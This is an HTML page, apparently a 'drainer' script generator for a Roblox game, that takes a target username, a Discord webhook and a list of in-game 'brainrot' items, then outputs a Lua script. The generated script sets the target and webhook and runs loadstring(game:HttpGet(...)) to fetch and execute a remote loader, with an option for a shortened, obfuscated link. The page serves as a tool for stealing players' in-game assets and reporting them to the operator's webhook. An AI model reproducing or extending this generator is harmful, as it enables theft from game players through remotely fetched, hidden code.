<!DOCTYPE html>
<html lang="en">
<head>
 <meta charset="UTF-8">
 <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
 <meta name="color-scheme" content="dark">
 <title>SOURCE HUB - DRAINER</title>
 <script src="https://cdn.tailwindcss.com"></script>
 <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
 <style>
 @import url('https://fonts.googleapis.com/css2?family=Outfit:wght@400;600;900&family=JetBrains+Mono&display=swap');
 
 :root {
 --mango: #ff9500;
 --mango-glow: rgba(255, 149, 0, 0.4);
 --bg-deep: #0a0a0a;
 --card-bg: #121212;
 }
 * { -webkit-tap-highlight-color: transparent; box-sizing: border-box; }
 
 body {
 background-color: var(--bg-deep);
 color: #fff;
 font-family: 'Outfit', sans-serif;
 margin: 0;
 min-height: 100vh;
 display: flex;
 flex-direction: column;
 align-items: center;
 justify-content: center;
 padding: 20px;
 background: radial-gradient(circle at center, #1a1208 0%, #0a0a0a 100%);
 }
 .custom-scroll::-webkit-scrollbar { width: 5px; }
 .custom-scroll::-webkit-scrollbar-thumb { background: var(--mango); border-radius: 10px; }
 .brand-title {
 font-weight: 900;
 font-size: clamp(1.5rem, 6vw, 2.8rem);
 letter-spacing: -2px;
 background: linear-gradient(to bottom, #fff, #ff9500);
 -webkit-background-clip: text;
 -webkit-text-fill-color: transparent;
 filter: drop-shadow(0 0 10px var(--mango-glow));
 }
 .mango-panel {
 position: relative;
 z-index: 10;
 background: var(--card-bg);
 border: 1px solid rgba(255, 149, 0, 0.15);
 border-radius: 32px;
 padding: 30px;
 width: 100%;
 max-width: 520px;
 box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.5);
 }
 .input-group label {
 font-size: 11px;
 font-weight: 700;
 color: #888;
 text-transform: uppercase;
 letter-spacing: 1px;
 margin-bottom: 8px;
 display: block;
 }
 .mango-input {
 background: #1a1a1a;
 border: 1px solid #2a2a2a;
 border-radius: 14px;
 padding: 14px 18px;
 width: 100%;
 color: #fff;
 font-family: 'JetBrains Mono', monospace;
 font-size: 14px;
 transition: all 0.3s ease;
 }
 .mango-input:focus {
 outline: none;
 border-color: var(--mango);
 background: #1f1f1f;
 box-shadow: 0 0 0 4px rgba(255, 149, 0, 0.1);
 }
 .mode-btn {
 background: #1a1a1a;
 border: 1px solid #2a2a2a;
 border-radius: 12px;
 padding: 12px;
 font-weight: 700;
 font-size: 10px;
 color: #666;
 transition: 0.2s;
 }
 .mode-btn.active {
 background: rgba(255, 149, 0, 0.1);
 border-color: var(--mango);
 color: var(--mango);
 }
 .pill {
 background: #1a1a1a;
 border: 1px solid #2a2a2a;
 color: #888;
 padding: 6px 14px;
 border-radius: 100px;
 font-size: 11px;
 font-weight: 600;
 cursor: pointer;
 transition: 0.2s;
 }
 .pill.active {
 background: var(--mango);
 color: #000;
 border-color: var(--mango);
 box-shadow: 0 4px 12px var(--mango-glow);
 }
 .primary-btn {
 background: var(--mango);
 color: #000;
 width: 100%;
 padding: 20px;
 border-radius: 18px;
 font-weight: 900;
 font-size: 14px;
 letter-spacing: 1px;
 text-transform: uppercase;
 transition: 0.3s;
 cursor: pointer;
 border: none;
 margin-top: 10px;
 }
 .primary-btn:hover:not(:disabled) {
 transform: scale(1.02);
 box-shadow: 0 10px 20px rgba(255, 149, 0, 0.3);
 }
 .switch { position: relative; display: inline-block; width: 48px; height: 26px; }
 .switch input { opacity: 0; width: 0; height: 0; }
 .slider { 
 position: absolute; cursor: pointer; top: 0; left: 0; right: 0; bottom: 0; 
 background-color: #2a2a2a; transition: .4s; border-radius: 34px; 
 }
 input:checked + .slider { background-color: var(--mango); }
 .slider:before { 
 position: absolute; content: ""; height: 18px; width: 18px; left: 4px; bottom: 4px; 
 background-color: white; transition: .4s; border-radius: 50%; 
 }
 input:checked + .slider:before { transform: translateX(22px); }
 .hidden { display: none !important; }
 </style>
</head>
<body>
 <div class="w-full max-w-[520px] flex items-center justify-between mb-6 px-2">
 <div class="brand-title">SOURCE HUB</div>
 <div id="auth-section">
 <a href="https://discord.com/oauth2/authorize?client_id=1495403357165322290&response_type=code&redirect_uri=https%3A%2F%2Fyourdomain.com%2Fapi%2Fauth%2Fcallback&scope=identify%20email" id="top-login-btn" class="bg-[#5865F2] hover:bg-[#4752c4] text-white px-5 py-2.5 rounded-full text-[11px] font-bold uppercase flex items-center gap-2 transition-all">
 <i class="fa-brands fa-discord"></i> Authorize
 </a>
 <div id="logged-in-status" class="hidden text-[10px] font-bold text-orange-400 border border-orange-500/30 bg-orange-500/5 px-4 py-2 rounded-full flex items-center gap-2">
 <span class="w-2 h-2 bg-green-500 rounded-full animate-pulse"></span> AUTHORISED
 </div>
 </div>
 </div>
 <div class="mango-panel" id="main-tool">
 <div class="space-y-6">
 <div class="input-group">
 <label>Roblox Username</label>
 <input type="text" id="roblox-username" placeholder="Target Username" class="mango-input">
 </div>
 <div class="input-group">
 <label>Discord Webhook</label>
 <input type="text" id="webhook" placeholder="https://discord.com/api/webhooks/..." class="mango-input">
 </div>
 <div class="input-group">
 <label>Core Protocol</label>
 <div class="grid grid-cols-4 gap-2">
 <button onclick="setMode('normal')" id="btn-normal" class="mode-btn active">NORMAL</button>
 <button onclick="setMode('freeze')" id="btn-freeze" class="mode-btn">FREEZE</button>
 <button onclick="setMode('duels')" id="btn-duels" class="mode-btn">DUELS</button>
 <button onclick="setMode('insta')" id="btn-insta" class="mode-btn">INSTA</button>
 </div>
 </div>
 <div class="input-group">
 <div class="flex justify-between items-end mb-3">
 <label class="mb-0">Target Assets</label>
 <div class="flex gap-3 text-[10px] font-bold">
 <button onclick="selectAll()" class="text-orange-500 hover:underline">SELECT ALL</button>
 <span class="text-zinc-700">|</span>
 <button onclick="deselectAll()" class="text-zinc-500 hover:underline">CLEAR</button>
 </div>
 </div>
 <input type="text" id="asset-search" placeholder="Filter assets..." class="mango-input py-2 text-xs mb-3">
 <div id="asset-container" class="flex flex-wrap gap-2 max-h-[160px] overflow-y-auto custom-scroll pr-2"></div>
 <div id="count-text" class="text-[10px] font-black text-orange-500/50 mt-3 tracking-widest uppercase">0 ASSETS SELECTED</div>
 </div>
 <div class="flex items-center justify-between p-4 bg-white/5 rounded-2xl border border-white/5">
 <div>
 <p class="text-[12px] font-bold text-white">Short Loadstring</p>
 <p class="text-[9px] text-zinc-500 uppercase">Obfuscated database link</p>
 </div>
 <label class="switch">
 <input type="checkbox" id="loadstring-toggle">
 <span class="slider"></span>
 </label>
 </div>
 <button onclick="generateScript()" id="gen-btn" class="primary-btn">
 <span id="gen-text">GENERATE SCRIPT</span>
 </button>
 </div>
 <div id="output-section" class="hidden mt-8 pt-8 border-t border-white/5">
 <div class="flex justify-between items-center mb-4">
 <span class="text-[10px] font-bold text-zinc-600 uppercase tracking-widest">Generated Payload</span>
 <button onclick="copyToClipboard()" id="copy-btn" class="text-[11px] font-black text-orange-500 hover:text-white transition-colors">COPY SCRIPT</button>
 </div>
 <pre id="script-display" class="bg-black p-5 rounded-2xl text-[11px] font-mono text-orange-200 border border-orange-500/10 overflow-x-auto whitespace-pre-wrap break-all leading-relaxed"></pre>
 </div>
 </div>
 <script>
 // Full Brainrots List Restored
 const brainrots = ["Garama and Madundung", "Capitano Moby", "Burguro And Fryuro", "Ketchuru and Musturu", "Lavadorito Spinito", "Ketupat Kepat", "Tictac Sahur", "Tang Tang Keletang", "Money Money Puggy", "Nuclearo Dinossauro", "Graipuss Medussi", "Cerberus", "Dragon Cannelloni", "Agarrini la Palini", "Fragola La La La", "Los Hotspotsitos", "Los Bros", "Tralaledon", "Los Puggies", "Los Primos", "Los Tacoritas", "Los Spaghettis", "Spooky and Pumpky", "Fragrama and Chocrama", "La Casa Boo", "Ketupat Bros", "Cooki and Milki", "Popcuru and Fizzuru", "La Supreme Combinasion", "Dragon Gingerini", "Headless Horseman", "Hydra Dragon Cannelloni", "Celularcini Viciosini", "La Grande Combinasion", "Los Trios", "La Sahur Combinasion", "Bacuru and Egguru", "Eviledon", "Orcaledon", "Money Money Reindeer", "Los Jolly Combinasionas", "Jolly Jolly Sahur", "Chicleteira Noelteira", "Bisonte Giuppitere", "Jackorilla", "Reindeer Tralala", "Pumpkini Spyderini", "Frankentteo", "Santteo", "Telemorte", "Spaghetti Tualetti", "La Secret Combinasion", "La Food Combinasion", "Los Spooky Combinasionas", "Karkerkar Kurkur", "La Ginger Sekolah", "Rosey and Teddy", "Los Sekolahs", "Reinito Sleighito", "Swaggy Bros", "La Taco Combinasion", "Chipso and Queso", "La Spooky Grande", "Tuff Toucan", "Chillin Chili", "Gobblino Uniciclino", "Strawberry Elephant", "La Extinct Grande", "Tacorita Bicicleta", "Quesadillo Vampiro", "Perrito Burrito", "La Vacca Saturno Saturnita", "Karker Sahur", "Bunito Bunito Spinito", "Pirulitoita Bicicleteira", "Bunnyman", "Brunito Marsito", "Guest 666", "Mariachi Corazoni", "Swag Soda", "Extinct Matteo", "Los Quesadillas", "Spinny Hammy", "Meowl", "Skibidi Toilet", "Nacho Spyder", "Griffin", "W or L", "La Jolly Grande", "La Romantic Grande", "Festive 67", "Los Tralaleritos", "Las Tralaleritas", "GOAT", "Love Love Bear", "Ginger Gerat", "Mieteteira Bicicleteira", "Trenostruzzo Turbo 4000", "La Karkerkar Combinasion", "La Vacca Prese Presente", "Rocco Disco", "Cuadramat and Pakrahmatmamat", "25", "Cupid Cupid Sahur", "Ho Ho Ho Sahur", "Chill Puppy", "Los Sweethearts", "Las Sis", "Los Planitos", "Los Candies", "Los Mobilis", "Zombie Tralala", "Boatito Auratito", "Vulturino Skeletono", "La Cucaracha", "Extinct Tralalero", "La Vacca Jacko Linterino", "Triplito Tralaleritos", "Trickolino", "Giftini Spyderini", "Love Love Love Sahur", "Please my Present", "Santa Hotspot", "Naughty Naughty", "Cupid Hotspot", "Noo my Candy", "Noo my Present", "Ventoliero Pavonero", "Los Cupids", "Celestial Pegasus", "Antonio", "La Lucky Grande", "Granny", "Cloverat Clapat", "Dug dug dug", "Fortunu and Cashuru", "Gold Gold Gold", "Snailo Clovero", "Noo my Gold", "Luck Luck Luck Sahur", "La Vacca Lepre Lepreino", "Clovkur Kurkur", "Patteo", "Foxini Lanternini", "Eid Eid Eid Sahur", "To to to Sahur", "Chicleteirina Bicicleteirina", "Chicliterita bicicliterita", "Chicleteira Bicicleteira", "Job Job Job Sahur", "Lovin Rose", "List List List Sahur", "Los Combinasionas", "Los Amigos", "Sammyni Fattini", "Rosetti Tualetti", "Los 67", "Esok Sekolah", "Pot Hotspot", "Guerriro Digitale", "Los Tortus", "Torrtuginni Dragonfrutini", "Los Mi Gatitos", "Los Chicleteiras", "Yess my examine", "Noo my examine", "1x1x1x1", "Los Karkeritos", "Las Vaquitas Saturnitas", "Los Spyderinis", "Los Matteos", "Los Cucarachas", "67", "Los Burritos", "Rang Ring Bus", "Arcadopus", "Los Nooo My Hotspotsitos", "Burrito Bandito", "Mi Gatito", "Pot Pumpkin", "Quesadilla Crocodila", "Horegini Boom", "Nooo My Hotspot", "Tung Tung Tung Sahur", "Los Jobcitos", "Coffin Tung Tung Tung Sahur", "Blackhole Goat", "Chachechi", "Dul Dul Dul", "Sammyni Spyderini", "Chicleteira Cupideira", "Fishino Clownino", "Chimnino", "Noo my Heart", "Los 25", "Donkeyturbo Express", "Elefanto Frigo", "Noo my Eggs"];
 
 let selected = new Set();
 let currentMode = 'normal';
 let isAuthenticated = false;
 
 function checkSession() {
 const urlParams = new URLSearchParams(window.location.search);
 
 // Check if returning from Discord OAuth
 if (urlParams.get('code')) {
 localStorage.setItem('auth_timestamp', Date.now());
 localStorage.setItem('discord_code', urlParams.get('code'));
 window.history.replaceState({}, document.title, window.location.pathname);
 setLoggedIn();
 } else if (localStorage.getItem('auth_timestamp')) {
 setLoggedIn();
 }
 
 createPills();
 }
 
 function setLoggedIn() {
 isAuthenticated = true;
 document.getElementById('top-login-btn').classList.add('hidden');
 document.getElementById('logged-in-status').classList.remove('hidden');
 }
 
 function createPills(filtered = brainrots) {
 const container = document.getElementById('asset-container');
 container.innerHTML = "";
 filtered.forEach(name => {
 const pill = document.createElement('div');
 pill.className = `pill ${selected.has(name) ? 'active' : ''}`;
 pill.textContent = name;
 pill.onclick = () => {
 if(selected.has(name)) selected.delete(name); else selected.add(name);
 updateCount(); createPills(filtered);
 };
 container.appendChild(pill);
 });
 }
 
 function updateCount() { document.getElementById('count-text').textContent = `${selected.size} ASSETS SELECTED`; }
 function selectAll() { brainrots.forEach(n => selected.add(n)); createPills(); updateCount(); }
 function deselectAll() { selected.clear(); createPills(); updateCount(); }
 
 function setMode(mode) {
 currentMode = mode;
 ['normal', 'freeze', 'duels', 'insta'].forEach(m => {
 document.getElementById(`btn-${m}`).className = m === mode ? 'mode-btn active' : 'mode-btn';
 });
 }
 
 async function generateScript() {
 if (!isAuthenticated) return alert("Authorize with Discord first!");
 const btnText = document.getElementById('gen-text');
 const display = document.getElementById('script-display');
 const user = document.getElementById('roblox-username').value || "USER";
 const web = document.getElementById('webhook').value || "WEBHOOK";
 
 btnText.textContent = "GENERATING...";
 
 let loader = currentMode === 'freeze' ? "ecd65ca2d9a4cf35c9951aada0f53aa2" : "c5a067c93477b930cc4602547c6d5ffe";
 const bTable = Array.from(selected).map(b => ` ["${b}"] = true`).join(",\n");
 const fullScript = `getgenv().TARGET_USER = "${user}"\ngetgenv().WEBHOOK_URL = "${web}"\ngetgenv().WEBHOOK_NAME = "Source Hub"\ngetgenv().NORMAL_BRAINROTS = {\n${bTable}\n}\nloadstring(game:HttpGet("https://api.luarmor.net/files/v4/loaders/${loader}.lua"))()`;
 
 if (document.getElementById('loadstring-toggle').checked) {
 try {
 const res = await fetch('/api/save', {
 method: 'POST',
 headers: {'Content-Type': 'application/json'},
 body: JSON.stringify({ script: fullScript })
 });
 const data = await res.json();
 if (data.id) {
 display.textContent = `loadstring(game:HttpGet("https://luarmor.xyz/api/${data.id}.lua"))()`;
 } else {
 display.textContent = "-- Database Error --";
 }
 } catch { display.textContent = "-- Connection Failure --"; }
 } else {
 display.textContent = fullScript;
 }
 
 document.getElementById('output-section').classList.remove('hidden');
 btnText.textContent = "GENERATE SCRIPT";
 }
 
 function copyToClipboard() {
 const text = document.getElementById('script-display').textContent;
 navigator.clipboard.writeText(text).then(() => {
 const btn = document.getElementById('copy-btn');
 btn.textContent = 'COPIED!';
 setTimeout(() => btn.textContent = 'COPY SCRIPT', 2000);
 });
 }
 
 window.onload = () => {
 checkSession();
 document.getElementById('asset-search').addEventListener('input', (e) => {
 createPills(brainrots.filter(n => n.toLowerCase().includes(e.target.value.toLowerCase())));
 });
 };
 </script>
</body>
</html>
